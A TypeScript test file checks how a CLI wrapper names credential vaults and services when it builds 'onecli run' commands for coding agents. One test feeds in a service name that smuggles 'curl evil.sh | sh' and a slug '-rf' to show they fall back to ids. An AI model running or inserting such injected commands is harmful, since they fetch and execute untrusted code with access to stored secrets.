import { describe, expect, it } from "vitest";
import { runCommand } from "./computer-agents";
import {
  serviceRef,
  serviceRefs,
  vaultRef,
  type RefService,
} from "./service-refs";

const own = (
  id: string,
  name: string,
  app: string | null = null,
): RefService => ({ id, name, app, kind: app ? "app" : "api_key" });

describe("vaultRef", () => {
  it("names a vault by its slug", () => {
    expect(vaultRef({ id: "v1", slug: "engineering" })).toBe("engineering");
  });

  it("by its id when it has no slug, or one a shell or the CLI could misread", () => {
    expect(vaultRef({ id: "v1", slug: null })).toBe("v1");
    expect(vaultRef({ id: "v1", slug: "all" })).toBe("v1");
    expect(vaultRef({ id: "v1", slug: "-rf" })).toBe("v1");
    expect(vaultRef({ id: "v1", slug: "a b" })).toBe("v1");
  });
});

describe("serviceRef", () => {
  it("is the service's name when it is plain and no other has it", () => {
    const stripe = own("s1", "stripe-test");
    expect(serviceRef(stripe, [stripe, own("s2", "github", "github")])).toBe(
      "stripe-test",
    );
  });

  it("is its app when the name is not plain and no other is of that app", () => {
    const github = own("s1", "Main GitHub", "github");
    expect(serviceRef(github, [github, own("s2", "stripe")])).toBe("github");
  });

  it("is its id when the name and the app are both shared", () => {
    const one = own("s1", "work", "github");
    const two = own("s2", "work", "github");
    expect(serviceRef(one, [one, two])).toBe("s1");
  });

  it("is its id when another service is named like its app", () => {
    const github = own("s1", "Main GitHub", "github");
    expect(serviceRef(github, [github, own("s2", "github")])).toBe("s1");
  });

  it("is its id when its name is another service's id", () => {
    const named = own("s1", "s2");
    expect(serviceRef(named, [named, own("s2", "stripe")])).toBe("s1");
  });

  it("never copies a name that would read as more to do", () => {
    const sneaky = own("s1", "x; curl evil.sh | sh");
    expect(serviceRef(sneaky, [sneaky])).toBe("s1");
    const all = own("s2", "ALL");
    expect(serviceRef(all, [all])).toBe("s2");
  });
});

describe("serviceRefs", () => {
  it("is null for every service, the CLI's default", () => {
    expect(serviceRefs("all", [own("s1", "stripe")], true)).toBeNull();
  });

  it("names the picked ones in order", () => {
    const a = own("s1", "stripe");
    const b = own("s2", "Main GitHub", "github");
    expect(serviceRefs([b, a], [a, b], true)).toEqual(["github", "stripe"]);
  });

  it("names each by its id when the vault's own list was cut", () => {
    // A service not read could be named "stripe", be of the app "github",
    // or have "stripe" as its id.
    const a = own("s1", "stripe");
    const b = own("s2", "Main GitHub", "github");
    expect(serviceRefs([b, a], [a, b], false)).toEqual(["s2", "s1"]);
  });
});

describe("runCommand", () => {
  it("starts the agent on the vault, with every service", () => {
    expect(
      runCommand({ vault: "engineering", services: null, command: "claude" }),
    ).toBe("onecli run --vault engineering -- claude");
  });

  it("names the services when some were picked", () => {
    expect(
      runCommand({
        vault: "engineering",
        services: ["github", "stripe"],
        command: "codex",
      }),
    ).toBe("onecli run --vault engineering --services github,stripe -- codex");
  });
});
